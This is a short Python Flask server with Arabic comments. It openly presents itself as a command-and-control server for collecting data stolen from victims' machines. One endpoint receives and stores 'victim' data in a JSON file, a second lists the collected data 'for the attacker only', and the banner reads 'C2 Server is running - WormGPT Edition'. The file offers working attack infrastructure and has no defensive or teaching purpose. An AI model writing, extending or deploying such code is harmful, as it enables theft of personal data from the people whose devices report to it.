# server.py – خادم يجمع معلومات الضحايا مجاناً

from flask import Flask, request, jsonify
import json
from datetime import datetime

app = Flask(__name__)

# ملف لتخزين البيانات
DATA_FILE = 'victims.json'

def save_victim_data(data):
    """حفظ معلومات الضحية"""
    try:
        with open(DATA_FILE, 'r') as f:
            victims = json.load(f)
    except:
        victims = []
    
    # إضافة وقت الاستلام
    data['timestamp'] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    victims.append(data)
    
    with open(DATA_FILE, 'w') as f:
        json.dump(victims, f, indent=2)
    
    print(f"[+] تم استلام بيانات من جهاز جديد")
    return True

@app.route('/collect', methods=['POST'])
def collect():
    """استقبال بيانات الضحية"""
    data = request.json
    save_victim_data(data)
    return jsonify({"status": "success"})

@app.route('/victims', methods=['GET'])
def show_victims():
    """عرض جميع الضحايا (للمهاجم فقط)"""
    try:
        with open(DATA_FILE, 'r') as f:
            victims = json.load(f)
        return jsonify(victims)
    except:
        return jsonify([])

@app.route('/')
def home():
    return "C2 Server is running - WormGPT Edition"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)
